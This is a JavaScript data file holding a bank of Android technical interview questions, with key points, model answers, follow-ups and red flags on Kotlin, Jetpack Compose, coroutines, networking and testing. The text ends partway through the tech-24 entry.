QuestionDB.register('android',
[
  {
    id: 'tech-1',
    type: 'technical',
    num: 1,
    difficulty: 'E',
    star: true,
    section: 'Kotlin',
    title: 'What is the difference between `val` and `var`?',
    tags: [ 'kotlin', 'basics' ],
    related: [ 'tech-2', 'tech-5' ],
    keyPoints: `- \`val\` = read-only reference (immutable reference, not necessarily immutable object)
- \`var\` = mutable reference
- \`val list = mutableListOf(...)\` — the reference is fixed but the list contents can change`,
    answer: `- \`val\` freezes the reference, not the contents — \`val\` list still mutates internally
- \`var\` lets you point at a different object at any time`,
    followUp: `**Follow-up:** Can a \`val\` property return different values over time?
> Yes — a \`val\` only forbids reassignment. A custom getter (\`val isEmpty get() = size == 0\`) or a delegate can compute a new value on each read, and the object a \`val\` points to can itself mutate.`,
    redFlags: `- Says \`val\` means the object is immutable (conflates reference vs. content)`,
  },
  {
    id: 'tech-2',
    type: 'technical',
    num: 2,
    difficulty: 'M',
    star: true,
    section: 'Kotlin',
    title: '`data class` vs regular class: when do you use each?',
    tags: [ 'kotlin', 'classes' ],
    related: [ 'tech-1', 'tech-4' ],
    keyPoints: `- Generated from the **primary constructor** properties: \`equals()\`/\`hashCode()\`, \`toString()\`, \`copy()\` and \`componentN()\` (destructuring)
- Value-semantics test: if two instances with equal fields should be interchangeable, it is a data class — DTOs, API models, UI state, value objects like \`Money\`
- Keep identity types regular classes: a \`ViewModel\`, repository, \`View\`, or anything owning a resource (coroutine scope, cursor, socket) — field equality is the wrong notion of "same" for them
- Only primary-constructor properties take part: a property declared in the class body is ignored by \`equals\`, \`hashCode\`, \`toString\` and \`copy\`
- Prefer \`val\` properties: mutating a \`var\` of an instance used as a \`HashMap\` key or \`Set\` element changes its hash and the lookup silently fails
- \`copy()\` is shallow — a nested \`MutableList\` is shared between the original and the copy, so keep UI state deeply immutable
- Restrictions: at least one primary-constructor parameter; cannot be \`abstract\`, \`open\`, \`sealed\` or \`inner\`; may implement interfaces. A \`data object\` (Kotlin 1.9+) gives a readable \`toString()\` for singleton states such as \`Loading\`

\`\`\`kotlin
data class CartUiState(val items: List<Item> = emptyList(), val loading: Boolean = false)
val next = state.copy(loading = true)   // new instance, items list shared
\`\`\``,
    answer: `- A \`data class\` generates \`equals\`/\`hashCode\`/\`toString\`/\`copy\`/\`componentN\` from its primary-constructor properties — value semantics
- Use it for DTOs, UI state and value objects; keep identity- or resource-owning types (ViewModel, repository, View) regular classes
- Only primary-constructor properties count toward equality, and \`copy()\` is shallow`,
    followUp: `**Follow-up:** What's the problem with using a \`data class\` for a \`ViewModel\`?
> \`equals()\` compares field values — two VMs with same state would be "equal" even though they're different instances. Also, \`copy()\` on a VM that holds coroutine scopes is dangerous.`,
    redFlags: `- Says "always use data class for everything"`,
  },
  {
    id: 'tech-3',
    type: 'technical',
    num: 3,
    difficulty: 'M',
    star: true,
    section: 'Kotlin',
    title: 'When do you use `apply`, `let`, `run`, `also` and `with`?',
    tags: [ 'kotlin', 'functional', 'null-safety' ],
    related: [ 'tech-5', 'tech-40' ],
    keyPoints: `| Function | Receiver | Returns | Typical use |
|---|---|---|---|
| \`apply\` | \`this\` | receiver | Builder-style object config |
| \`also\` | \`it\` | receiver | Side-effects (logging, validation) |
| \`let\` | \`it\` | lambda result | Null checks, transforms |
| \`run\` | \`this\` | lambda result | Object config + compute result |
| \`with\` | \`this\` | lambda result | Non-extension, group ops on object |`,
    answer: `- \`apply\`/\`also\` hand back the receiver; \`let\`/\`run\`/\`with\` hand back the lambda result
- \`apply\`/\`run\`/\`with\` bind \`this\`; \`let\`/\`also\` expose the value as \`it\`
- \`apply\` to configure, \`also\` for side effects, \`let\` for null-guarded transforms`,
    followUp: `**Follow-up:** Show me how you'd use \`let\` for null safety.
\`\`\`kotlin
user?.let { sendEmail(it.email) }
\`\`\`

**Follow-up:** When would you reach for run over let?`,
    redFlags: `- Can only name 2-3, can't explain the receiver/return distinction
- Uses \`!!\` instead of \`let\` for null handling`,
  },
  {
    id: 'tech-4',
    type: 'technical',
    num: 4,
    difficulty: 'M',
    star: false,
    section: 'Kotlin',
    title: 'Sealed classes vs enums: what is the difference?',
    tags: [ 'kotlin', 'classes', 'state', 'palo-alto' ],
    related: [ 'tech-2', 'tech-138' ],
    keyPoints: `- \`sealed class\` = closed type hierarchy; direct subclasses must be in the same package and module (Kotlin 1.5+; earlier, the same file)
- Each subclass can hold **different data**; enum instances all have the same shape
- Used for: UI state (\`Loading\`, \`Success(data)\`, \`Error(message)\`), Result types, navigation events`,
    answer: `- Pick a sealed type when variants carry different data; an enum when they are just labelled constants
- Model UI state and results as sealed types so every \`when\` must handle each case
- Adding a subtype then becomes a compile error at each unhandled \`when\` — that is the payoff`,
    followUp: `**Follow-up:** Why does \`when\` on a sealed class not need an \`else\` branch?
> Compiler knows all subclasses at compile time → exhaustive check`,
    redFlags: `- Confuses sealed class with abstract class
- Adds an \`else\` branch to a \`when\` over a sealed type, silently opting out of the exhaustiveness check`,
  },
  {
    id: 'tech-5',
    type: 'technical',
    num: 5,
    difficulty: 'E',
    star: false,
    section: 'Kotlin',
    title: 'Explain Kotlin null safety.',
    tags: [ 'kotlin', 'null-safety' ],
    related: [ 'tech-1', 'tech-3' ],
    keyPoints: `- Types are non-null by default; \`String?\` opts into null and the compiler forces you to handle it before use
- \`?.\` safe call returns null when the receiver is null, and chains short-circuit: \`user?.address?.city\`
- \`?:\` Elvis evaluates its right side only when the left is null — and the right side can \`return\` or \`throw\`: \`val id = arg ?: return\`
- \`!!\` throws \`NullPointerException\`; when you truly hold a guarantee the type system can't see, prefer \`requireNotNull(x) { "why" }\` / \`checkNotNull\` for a readable failure
- Smart casts: after \`if (x != null)\` the compiler treats \`x\` as non-null — for local \`val\`s and stable properties, not for a mutable \`var\` property that could change between check and use (copy it to a local or use \`?.let\`)
- Platform types (\`String!\`) from un-annotated Java skip the checks — declare the Kotlin type explicitly at the boundary or annotate the Java side
- \`as?\` is a safe cast that yields null instead of \`ClassCastException\`; \`filterNotNull()\` / \`mapNotNull\` clean collections
- \`lateinit var\` is for framework- or DI-initialised fields; reading it early throws \`UninitializedPropertyAccessException\` (\`::field.isInitialized\` checks)

\`\`\`kotlin
val city = user?.address?.city ?: "Unknown"
val token = requireNotNull(session.token) { "token missing after login" }
\`\`\``,
    answer: `- \`?.\` short-circuits to null, \`?:\` supplies a fallback (or returns/throws), \`!!\` asserts non-null and throws NPE otherwise
- Default to \`?.\`/\`?:\`; treat \`!!\` as a crash chosen in advance, used only with a guarantee the type system can't see
- Resolve nullability at the boundaries (parsing, Java/platform calls) so the core works with non-null types`,
    followUp: `**Follow-up:** When is \`!!\` acceptable?
> Only when you have a guarantee outside the type system (e.g., a field always set by framework before use, test code). Even then, prefer a clear error message.`,
    redFlags: `- Uses \`!!\` liberally without acknowledging the risk
- Lets platform types (\`String!\` from Java) flow through the codebase unchecked`,
  },
  {
    id: 'tech-6',
    type: 'technical',
    num: 6,
    difficulty: 'M',
    star: true,
    section: 'Android Core',
    title: 'What happens in the Activity lifecycle on screen rotation?',
    tags: [ 'lifecycle', 'activity', 'truecaller' ],
    related: [ 'tech-75', 'tech-119' ],
    keyPoints: `- States: Created (\`onCreate\`), Started = visible (\`onStart\`), Resumed = interactive (\`onResume\`); back down through \`onPause\` (may still be partly visible: multi-window, a translucent activity on top), \`onStop\` (not visible), \`onDestroy\`. \`onRestart\` precedes \`onStart\` when returning from stopped
- Rotation (any unhandled configuration change — locale, dark mode, window resize): \`onPause → onStop → onSaveInstanceState → onDestroy → onCreate(bundle) → onStart → onRestoreInstanceState → onResume\`. From API 28, \`onSaveInstanceState\` runs after \`onStop\`; before that it ran before it
- What survives recreation: the \`ViewModel\` (its \`ViewModelStore\` is handed to the new instance), the saved-instance \`Bundle\` and \`SavedStateHandle\`. What is lost: fields of the old Activity instance
- Responsibilities: create UI and obtain the ViewModel in \`onCreate\`; start and stop visible work (location, sensors, flow collection via \`repeatOnLifecycle\`) in \`onStart\`/\`onStop\`; keep \`onPause\` fast because the next Activity's resume waits for it
- \`onDestroy\` is not guaranteed: a stopped app can be killed without it, so persist user data by \`onStop\`. \`isFinishing\` tells a real finish from a configuration change
- \`android:configChanges\` lets you handle a change yourself in \`onConfigurationChanged\` — legitimate for video or camera surfaces, otherwise it hides state bugs that process death (tech-95) later exposes
- Multi-window: several activities can be visible; since Android 10 all visible ones are resumed and \`onTopResumedActivityChanged\` marks the focused one`,
    answer: `- \`onCreate → onStart → onResume\` to become interactive; \`onPause → onStop → onDestroy\` on the way out
- Rotation destroys and recreates the Activity; the ViewModel and saved-instance state survive, Activity fields do not
- Never rely on \`onDestroy\` for must-run work — a process kill skips it; persist by \`onStop\``,
    followUp: `**Follow-up:** When does \`onDestroy\` NOT get called?
> System process kill (OOM, force stop) — OS kills process directly`,
    redFlags: `- Thinks \`onDestroy\` is always called
- Saves critical data in \`onDestroy\` instead of \`onStop\``,
  },
  {
    id: 'tech-8',
    type: 'technical',
    num: 8,
    difficulty: 'M',
    star: false,
    section: 'Android Core',
    title: 'How does `RecyclerView` recycling work?',
    tags: [ 'ui', 'recyclerview', 'performance' ],
    related: [ 'tech-35', 'tech-101', 'tech-184' ],
    keyPoints: `- Lookup order when a row is needed: scrap (views being re-laid out) → view cache (\`setItemViewCacheSize\`, default 2, same position needs no rebind) → \`RecycledViewPool\` (per view type, default 5 each, needs rebind) → \`onCreateViewHolder\` (inflate)
- The \`ViewHolder\` keeps the row's view references (today usually a ViewBinding), so binding is just setting data
- \`getItemViewType\` gives each layout its own pool; share one \`RecycledViewPool\` across nested horizontal carousels so they don't each inflate their own rows
- \`ListAdapter\`/\`AsyncListDiffer\` run \`DiffUtil\` off the main thread and dispatch granular \`notifyItem*\` calls — animations and no full rebind. \`notifyDataSetChanged()\` rebinds everything with no animation
- Keep \`onBindViewHolder\` cheap: no image decoding, date formatting or list filtering — precompute in the ViewModel and let an image loader do sized, cancellable loads
- Reset every property you set in bind (checked state, visibility, listeners), because a recycled holder still shows the previous item; keep per-item state in the item model, not the holder
- \`onViewRecycled\` cancels image requests and clears listeners; \`setHasFixedSize(true)\` skips re-measuring the RecyclerView when content changes don't affect its size
- The layout manager prefetches upcoming rows during idle frame time (\`setInitialPrefetchItemCount\` for nested lists). Compose's equivalent is \`LazyColumn\` with \`key\` and \`contentType\` (tech-203)`,
    answer: `- RecyclerView reuses ViewHolders from a per-type pool and rebinds them as rows scroll in, so inflation happens only when nothing can be reused
- The ViewHolder caches view references; \`ListAdapter\`/\`DiffUtil\` turn list updates into minimal, animated changes
- Keep \`onBindViewHolder\` cheap and reset every property it sets, because recycled holders carry the previous item's state`,
    followUp: `**Follow-up:** What's the difference between \`notifyDataSetChanged()\` and \`DiffUtil\`?
> \`notifyDataSetChanged\` redraws everything (no animations, poor performance). \`DiffUtil\` computes the diff and animates only changed rows.

**Follow-up:** How does the ViewHolder help avoid repeated findViewById calls?`,
    redFlags: `- Decodes images or formats heavy text inside \`onBindViewHolder\`
- Stores per-item state in the ViewHolder and sees it reappear on recycled rows`,
  },
  {
    id: 'tech-9',
    type: 'technical',
    num: 9,
    difficulty: 'E',
    star: false,
    section: 'Android Core',
    title: 'How do you investigate an ANR?',
    tags: [ 'performance', 'threading' ],
    related: [ 'tech-15', 'tech-35' ],
    keyPoints: `- ANR = Application Not Responding: an input event not handled within 5s, a foreground \`BroadcastReceiver.onReceive\` running past ~10s (background ~60s), or a service start/\`startForeground\` deadline missed
- Caused by: disk/network/DB on the main thread, long synchronous computation, lock contention or deadlock with a background thread, slow Binder calls into system services
- Investigation: Play Console Android Vitals ANR clusters, \`ApplicationExitInfo\` (API 30+, \`REASON_ANR\` with the trace) or Crashlytics ANR reports in the field, a bug report locally (the raw \`/data/anr\` traces need a debuggable or rooted device), StrictMode in debug
- Deep dive on ANR rate, thresholds and hidden causes: tech-210`,
    answer: `- Treat any blocking call on the main thread as a future ANR, however fast it is on your device
- Start from Play Vitals ANR clusters and the main-thread stack in the trace, not from guesses
- Keep StrictMode on in debug so disk/network-on-main fails loudly before release`,
    followUp: `**Follow-up:** How do you prevent ANRs proactively?
> StrictMode, move IO to coroutines with \`Dispatchers.IO\`, profile with Systrace/Perfetto`,
    redFlags: `- Assumes ANRs only come from network calls and misses lock contention or deadlocks on the main thread`,
  },
  {
    id: 'tech-12',
    type: 'technical',
    num: 12,
    difficulty: 'M',
    star: false,
    section: 'Jetpack',
    title: '`remember` vs `rememberSaveable` — when does each apply?',
    tags: [ 'compose', 'state' ],
    related: [ 'tech-138', 'tech-6' ],
    keyPoints: `- \`remember\`: survives recomposition, lost on config change or process death
- \`rememberSaveable\`: persists across config changes via \`Bundle\` (like \`onSaveInstanceState\`)
- Use \`rememberSaveable\` for UI state that should survive rotation (text input, scroll position)`,
    answer: `- Use \`remember\` for derived or cheap-to-rebuild state; \`rememberSaveable\` for what the user typed or chose
- Whatever \`rememberSaveable\` holds must fit in a Bundle — keep it small and saveable
- Big or shared screen state belongs in a ViewModel, not in either`,
    redFlags: `- Uses \`rememberSaveable\` everywhere "just in case"
- Puts a large list into \`rememberSaveable\` and hits \`TransactionTooLargeException\``,
  },
  {
    id: 'tech-13',
    type: 'technical',
    num: 13,
    difficulty: 'H',
    star: false,
    section: 'Jetpack',
    title: 'Which Compose side-effect API do you use, and when?',
    tags: [ 'compose', 'effects', 'coroutines' ],
    related: [ 'tech-138', 'tech-14', 'tech-207' ],
    keyPoints: `| Effect | Runs | Cleanup | Use case |
|---|---|---|---|
| \`LaunchedEffect(key)\` | on enter, and again whenever a key changes | coroutine cancelled on key change / leave | Suspend work driven by state: show a snackbar, start an animation |
| \`DisposableEffect(key)\` | on enter / key change | \`onDispose {}\` before re-run or leave | Register/unregister listeners, observers, callbacks |
| \`SideEffect\` | after every successful recomposition | none | Publish Compose state to non-Compose objects (analytics user props) |
| \`rememberCoroutineScope()\` | when you call \`launch\` (e.g. in onClick) | scope cancelled when leaving composition | Event-driven work started from callbacks |
| \`produceState\` | on enter / key change | coroutine cancelled | Turn a non-Compose source into \`State<T>\` |
| \`snapshotFlow { }\` | collected inside an effect | with the collecting coroutine | Turn Compose state reads into a \`Flow\` (scroll position → analytics) |

- **Keys decide correctness**: \`LaunchedEffect(Unit)\` runs once per entry into composition; use the inputs the work depends on as keys, otherwise the effect keeps using stale values
- **\`rememberUpdatedState(value)\`**: a long-lived effect that must see the latest lambda/value without restarting (a timeout calling the latest \`onTimeout\`)
- **Composition must be side-effect free**: it can run often, in any order, and may be discarded — network calls, logging or state writes directly in the body are bugs
- **Lifecycle-aware variants** (lifecycle-runtime-compose): \`LifecycleEventEffect(ON_RESUME)\`, \`LifecycleStartEffect\`/\`LifecycleResumeEffect\` with paired stop/pause cleanup
- **Don't use effects to load screen data**: a ViewModel initialised from navigation args survives rotation; a \`LaunchedEffect\` refetch re-runs whenever the composable re-enters composition

\`\`\`kotlin
DisposableEffect(lifecycleOwner) {
    val observer = LifecycleEventObserver { _, e -> if (e == Lifecycle.Event.ON_START) analytics.screen("cart") }
    lifecycleOwner.lifecycle.addObserver(observer)
    onDispose { lifecycleOwner.lifecycle.removeObserver(observer) }
}
\`\`\``,
    answer: `- \`LaunchedEffect(key)\` runs suspend work and restarts/cancels when keys change; \`DisposableEffect(key)\` pairs setup with \`onDispose\`
- \`SideEffect\` publishes state outward after every recomposition; \`rememberCoroutineScope\` launches from callbacks
- Pick keys from the inputs the work depends on, and keep the composable body itself free of side effects`,
    followUp: `**Follow-up:** A \`LaunchedEffect(Unit)\` starts a countdown that calls \`onTimeout\`. The parent passes a new lambda later — which one runs?
> The old one: the effect captured the lambda from its first composition and \`Unit\` never changes, so it never restarts. Wrap it with \`val currentOnTimeout by rememberUpdatedState(onTimeout)\` and call that inside the effect.`,
    redFlags: `- Puts network calls or state writes directly in the composable body (outside any effect)
- Uses \`LaunchedEffect(Unit)\` everywhere and reads stale parameters inside it
- Launches from \`GlobalScope\` in an onClick instead of \`rememberCoroutineScope()\``,
  },
  {
    id: 'tech-14',
    type: 'technical',
    num: 14,
    difficulty: 'M',
    star: true,
    section: 'Concurrency',
    title: 'What does `suspend` actually mean?',
    tags: [ 'coroutines', 'concurrency' ],
    related: [ 'tech-15', 'tech-16', 'tech-17' ],
    keyPoints: `- \`suspend\` marks a function that can be paused without blocking the thread
- Under the hood: CPS (continuation-passing style) transformation by compiler
- Thread is released while suspended, resumed on a different thread (or same, depending on dispatcher)`,
    answer: `- Marks a function that may pause partway without holding on to its thread
- The compiler achieves this with a continuation-passing style (CPS) rewrite
- On resume the thread may be a different one, depending on the dispatcher`,
    followUp: `**Follow-up:** Does suspending a coroutine block the thread?
> No — that's the entire point. Thread is free to do other work.

**Follow-up:** What happens to the thread when a coroutine suspends?`,
    redFlags: `- Thinks \`suspend\` = runs on background thread automatically
- Confuses blocking with suspending`,
  },
  {
    id: 'tech-15',
    type: 'technical',
    num: 15,
    difficulty: 'M',
    star: true,
    section: 'Concurrency',
    title: 'Which coroutine Dispatcher do you use, and when?',
    tags: [ 'coroutines', 'threading', 'palo-alto', 'truecaller' ],
    related: [ 'tech-14', 'tech-16' ],
    keyPoints: `- \`Dispatchers.Main\`: the UI thread (a Handler on the main Looper). \`Main.immediate\` skips the re-dispatch when already on main — \`viewModelScope\` and \`lifecycleScope\` use it
- \`Dispatchers.IO\`: blocking calls — file streams, raw SQLite/JDBC, legacy blocking SDKs. Up to max(64, cores) threads, and it shares threads with Default, so \`withContext(IO)\` from Default often doesn't even switch thread
- \`Dispatchers.Default\`: CPU-bound work — parsing a large payload, sorting, diffing, image math. Parallelism = number of cores (at least 2)
- \`limitedParallelism(n)\` carves a bounded view: \`IO.limitedParallelism(4)\` for a chatty SDK, \`Default.limitedParallelism(1)\` to confine mutable state to one worker at a time
- **Main-safety convention**: the function that blocks does its own \`withContext\`, so callers on Main never think about threads. Room \`suspend\` DAOs and Retrofit \`suspend\` calls are already main-safe — wrapping them in \`withContext(IO)\` is redundant
- \`Dispatchers.Unconfined\` runs on the caller's thread until the first suspension and resumes wherever it was resumed — not for app code; tests use \`StandardTestDispatcher\`/\`UnconfinedTestDispatcher\`
- Inject dispatchers (e.g. a Hilt \`@IoDispatcher\` qualifier) so tests can substitute a test dispatcher

\`\`\`kotlin
class ReportRepository(private val io: CoroutineDispatcher = Dispatchers.IO) {
    suspend fun export(file: File, rows: List<Row>) = withContext(io) {
        file.bufferedWriter().use { w -> rows.forEach { w.appendLine(it.csv()) } }
    }
}
\`\`\``,
    answer: `- Blocking I/O → \`IO\`; CPU work → \`Default\` (pool = cores); UI → \`Main\` (\`Main.immediate\` in lifecycle scopes)
- Switch with \`withContext\` inside the function that blocks, so every caller can stay on Main safely
- Never block Main, don't park long CPU loops on IO, and inject dispatchers so tests can swap them`,
    followUp: `**Follow-up:** What's \`Dispatchers.Unconfined\`?
> Runs in caller's thread until first suspension, then resumes in whatever thread. Mostly for testing.`,
    redFlags: `- Uses \`Dispatchers.IO\` for everything including computation`,
  },
  {
    id: 'tech-16',
    type: 'technical',
    num: 16,
    difficulty: 'M',
    star: false,
    section: 'Concurrency',
    title: '`launch` vs `async` — what\'s the difference?',
    tags: [ 'coroutines', 'concurrency', 'palo-alto' ],
    related: [ 'tech-14', 'tech-17' ],
    keyPoints: `- Both are \`CoroutineScope\` builders: they inherit the scope's context and become children of its \`Job\`
- \`launch\` returns a \`Job\` (\`join()\`, \`cancel()\`) — fire-and-forget; an uncaught exception propagates to the parent and, at the root, to a \`CoroutineExceptionHandler\`
- \`async\` returns \`Deferred<T>\` (a \`Job\` with a result); \`await()\` suspends for the value and rethrows a failure; \`awaitAll()\` for a list
- Parallel decomposition: start every \`async\` first, then await — \`async { a() }.await()\` straight away is sequential code with extra allocation
- Failure semantics depend on the parent: inside \`coroutineScope\` (regular \`Job\`) a failing \`async\` cancels its siblings and the scope immediately, before anyone awaits; inside \`supervisorScope\` the failure stays in the \`Deferred\` until \`await()\` — and is lost if nobody awaits
- Use \`launch\` for side effects; don't use \`async\` just to get a handle, and never \`GlobalScope.async\`
- \`CoroutineStart.LAZY\` defers start until \`await()\`/\`start()\` — rarely needed

\`\`\`kotlin
suspend fun loadHome(): Home = coroutineScope {
    val profile = async { api.profile() }
    val feed = async { api.feed() }
    Home(profile.await(), feed.await())   // either failure cancels the other
}
\`\`\``,
    answer: `- \`launch\` returns a \`Job\` for fire-and-forget work; \`async\` returns a \`Deferred<T>\` whose \`await()\` yields the result or rethrows
- Start all the \`async\`s before the first \`await\`, otherwise you've written sequential code
- In a regular scope a failing \`async\` cancels its siblings at once; under a supervisor the error waits in the \`Deferred\`, so someone must await it`,
    followUp: `**Follow-up:** How do you run two network calls in parallel and wait for both?
\`\`\`kotlin
val a = async { fetchUserProfile() }
val b = async { fetchUserFeed() }
val profile = a.await()
val feed = b.await()
\`\`\``,
    redFlags: `- Uses \`async\` + \`await\` immediately (equivalent to sequential, defeats the purpose)
- Starts an \`async\` whose result is never awaited, so its failure is silently lost`,
  },
  {
    id: 'tech-17',
    type: 'technical',
    num: 17,
    difficulty: 'M',
    star: false,
    section: 'Concurrency',
    title: 'What is structured concurrency?',
    tags: [ 'coroutines', 'concurrency', 'palo-alto' ],
    related: [ 'tech-14', 'tech-16' ],
    keyPoints: `- Every coroutine is started from a \`CoroutineScope\` and its \`Job\` becomes a child of the scope's \`Job\` — the coroutines form a tree
- Four guarantees: (1) a parent completes only after all its children (\`coroutineScope { }\` returns when every child is done); (2) cancelling a parent cancels every descendant; (3) a child's unhandled failure cancels the parent and therefore its siblings; (4) errors are never silently dropped — they surface at the parent, \`await()\` or a handler
- Lifecycle-bound scopes make this practical: \`viewModelScope\` is cancelled in \`onCleared()\`, \`lifecycleScope\` on \`ON_DESTROY\`; both use \`SupervisorJob() + Dispatchers.Main.immediate\`
- \`withContext\` and \`coroutineScope\` keep the structure (they are children); \`supervisorScope\` keeps it but stops upward failure propagation (tech-158)
- Ways to break it: \`GlobalScope\`, an ad-hoc \`CoroutineScope(Job())\` nobody cancels, or \`launch(Job())\` — passing a new \`Job\` detaches the child from its parent
- Work that must outlive a screen belongs in an injected application scope (\`CoroutineScope(SupervisorJob() + Dispatchers.Default)\` owned by the \`Application\`) or WorkManager, not \`GlobalScope\``,
    answer: `- Coroutines form a tree of \`Job\`s; a parent completes only after its children finish
- Cancel the parent and every child goes with it; an unhandled child failure cancels the parent and siblings (unless supervised)
- So no coroutine outlives its owner — work can't leak past a screen or ViewModel`,
    followUp: `**Follow-up:** What is a \`SupervisorScope\` and when would you use it?
> Child failures don't propagate to parent or siblings. Use when you want siblings to be independent (e.g., parallel independent tasks where one failing shouldn't cancel others).`,
    redFlags: `- Uses \`GlobalScope\` (leaks coroutines)`,
  },
  {
    id: 'tech-18',
    type: 'technical',
    num: 18,
    difficulty: 'M',
    star: true,
    section: 'Networking & Data',
    title: 'How does Retrofit work?',
    tags: [ 'networking', 'retrofit' ],
    related: [ 'tech-19', 'tech-20' ],
    keyPoints: `- Retrofit uses a \`ServiceInterface\` with annotations (\`@GET\`, \`@POST\`, etc.)
- At runtime, \`Proxy\` creates implementation, delegates to \`OkHttp\` for actual HTTP
- Converters (Gson, Moshi, Kotlinx Serialization) handle JSON ↔ model mapping
- Can return \`Call<T>\`, \`Flow<T>\`, \`suspend T\` depending on adapter`,
    answer: `- Think of Retrofit as a typed façade: you describe the API, it generates the calls
- All transport concerns (auth, retries, logging, caching) belong in the OkHttp client underneath
- Prefer \`suspend\` functions returning models or \`Response<T>\` in coroutine code over \`Call<T>\` callbacks`,
    followUp: `**Follow-up:** What's the role of \`OkHttp\` interceptors?
> Intercept requests/responses — add auth headers, log, retry, modify`,
    redFlags: `- Thinks Retrofit does the HTTP call itself
- Builds a new \`Retrofit\`/\`OkHttpClient\` per request, losing the shared connection pool and cache`,
  },
  {
    id: 'tech-19',
    type: 'technical',
    num: 19,
    difficulty: 'M',
    star: false,
    section: 'Networking & Data',
    title: 'When would you use Room vs DataStore vs SharedPreferences?',
    tags: [ 'storage', 'data', 'palo-alto' ],
    related: [ 'tech-18', 'tech-100' ],
    keyPoints: `- \`SharedPreferences\`: simple key-value, small amount of data, but synchronous and not type-safe
- \`DataStore\` (Proto or Preferences): async, coroutines-based, type-safe, replaces SharedPreferences
- \`Room\`: relational data, queries, migrations, large datasets`,
    answer: `- Relational data or anything you query → Room
- Small settings and flags → DataStore (Preferences for loose keys, Proto for a typed schema)
- Keep \`SharedPreferences\` only for legacy code you haven't migrated yet`,
    followUp: `**Follow-up:** What's the problem with \`SharedPreferences\` on the main thread?
> \`commit()\` is synchronous and blocks. \`apply()\` is async but has no error handling. \`DataStore\` is fully async.`,
    redFlags: `- Uses SharedPreferences for large datasets
- Reads SharedPreferences on the main thread during startup and blames "slow Application.onCreate"`,
  },
  {
    id: 'tech-20',
    type: 'technical',
    num: 20,
    difficulty: 'H',
    star: false,
    section: 'Networking & Data',
    title: 'How do you handle auth token refresh without race conditions?',
    tags: [ 'networking', 'concurrency', 'security' ],
    related: [ 'sd-9', 'tech-18', 'tech-37' ],
    keyPoints: `- An application interceptor attaches \`Authorization: Bearer <access>\`; OkHttp calls \`Authenticator.authenticate(route, response)\` when a response is 401
- The race: ten parallel calls all get 401 and each starts a refresh; with rotating refresh tokens the second refresh invalidates the first and the user is logged out
- Single-flight: take one lock, then check whether the token that failed is still the current one — if another thread already refreshed, just retry with the new token; otherwise refresh once
- \`Authenticator\` is synchronous and runs on an OkHttp worker thread, so a \`synchronized\` block (or \`runBlocking { mutex.withLock { } }\`) is acceptable here — never on the main thread
- Stop loops: count \`response.priorResponse\` and return \`null\` after one retry; call the token endpoint with a separate \`OkHttpClient\` that has no Authenticator, so a 401 there can't recurse
- Refresh failure (refresh token expired or revoked) → clear the session, emit a "session expired" event, route to login — don't retry
- Optionally refresh proactively when the token's expiry is near, but keep the 401 path as the source of truth; store tokens encrypted (tech-37)

\`\`\`kotlin
class TokenAuthenticator(private val store: TokenStore, private val refresher: Refresher) : Authenticator {
    override fun authenticate(route: Route?, response: Response): Request? {
        if (response.priorResponse != null) return null          // already retried once
        synchronized(this) {
            val current = store.accessToken
            val sent = response.request.header("Authorization")?.removePrefix("Bearer ")
            val token = if (sent != current) current               // someone refreshed meanwhile
                        else refresher.refreshBlocking() ?: run { store.clear(); return null }
            return response.request.newBuilder().header("Authorization", "Bearer $token").build()
        }
    }
}
\`\`\``,
    answer: `- Use OkHttp's \`Authenticator\`: it runs on a 401 and returns the request to retry with a fresh token
- Single-flight the refresh: one lock plus a "has someone already refreshed?" check, so N concurrent 401s cause one refresh
- Cap retries, refresh through a client without the Authenticator, and on refresh failure clear the session and go to login`,
    followUp: `**Follow-up:** Why not refresh inside a normal interceptor when you see a 401?
> You can, but you re-implement what \`Authenticator\` already gives you (retry wiring, \`priorResponse\` chain) and it is easy to refresh per request. Either way the single-flight lock and the "already refreshed?" check are the actual fix for the race.`,
    redFlags: `- Proposes refreshing the token inside every request independently
- Retries the refresh endlessly or calls the token endpoint through the same client and Authenticator`,
  },
  {
    id: 'tech-23',
    type: 'technical',
    num: 23,
    difficulty: 'M',
    star: true,
    section: 'Engineering',
    title: 'How do you unit test a ViewModel?',
    tags: [ 'testing', 'coroutines', 'viewmodel' ],
    related: [ 'tech-24', 'tech-75' ],
    keyPoints: `- \`viewModelScope\` runs on \`Dispatchers.Main\`, which doesn't exist on the JVM: a rule calls \`Dispatchers.setMain(StandardTestDispatcher())\` before each test and \`resetMain()\` after (the old \`TestCoroutineDispatcher\`/\`runBlockingTest\` are deprecated)
- \`runTest\` runs the test on a \`TestScope\` with virtual time — \`delay\`s are skipped, \`advanceUntilIdle()\`/\`advanceTimeBy()\` drive the scheduler; share the scheduler with the Main dispatcher so both advance together
- Inject a fake repository (and any injected dispatchers) so the ViewModel never touches the real data layer
- Assert \`StateFlow\` emissions with Turbine (\`test { awaitItem() }\`) or by reading \`uiState.value\` after \`advanceUntilIdle()\`. With \`StandardTestDispatcher\` the initial value is seen before \`init\` work runs; with \`UnconfinedTestDispatcher\` intermediate states can be skipped — pick deliberately
- For \`stateIn(WhileSubscribed)\` flows, a collector must be active or the upstream never starts — Turbine's \`test {}\` provides one

\`\`\`kotlin
@Test
fun \`shows error state when fetch fails\`() = runTest {
    Dispatchers.setMain(StandardTestDispatcher(testScheduler))
    try {
        val vm = FeedViewModel(FakeRepository(shouldFail = true))
        vm.uiState.test {
            assertEquals(UiState.Loading, awaitItem())
            assertEquals(UiState.Error, awaitItem())
        }
    } finally { Dispatchers.resetMain() }
}
\`\`\``,
    answer: `- Replace Main with \`Dispatchers.setMain(StandardTestDispatcher())\` and run the test in \`runTest\` with virtual time
- Inject a fake repository (and dispatchers) so the ViewModel never touches the real data layer
- Assert \`StateFlow\` emissions with Turbine (\`awaitItem\`) or \`value\` after \`advanceUntilIdle()\` — Loading first, then Error`,
    redFlags: `- Tests the ViewModel without injecting dependencies (can't substitute fakes)
- Still reaches for the deprecated \`TestCoroutineDispatcher\`/\`runBlockingTest\`, or uses \`Thread.sleep\` to wait for coroutines`,
  },
  {
    id: 'tech-24',
    type: 'technical',
    num: 24,
    difficulty: 'E',
    star: false,
    section: 'Engineering',
    title: 'Mockito vs MockK — which do you prefer and why?',
    tags: [ 'testing', 'mocking' ],
    related: [ 'tech-23', 'tech-61' ],
    keyPoints: `- **MockK** is Kotlin-native: mocks final classes, \`object\`s, companion objects, top-level and extension functions (\`mockkStatic\`), and suspend functions (\`coEvery\` / \`coVerify\`); \`slot<T>()\` captures arguments; mocks are strict unless \`relaxed = true\`
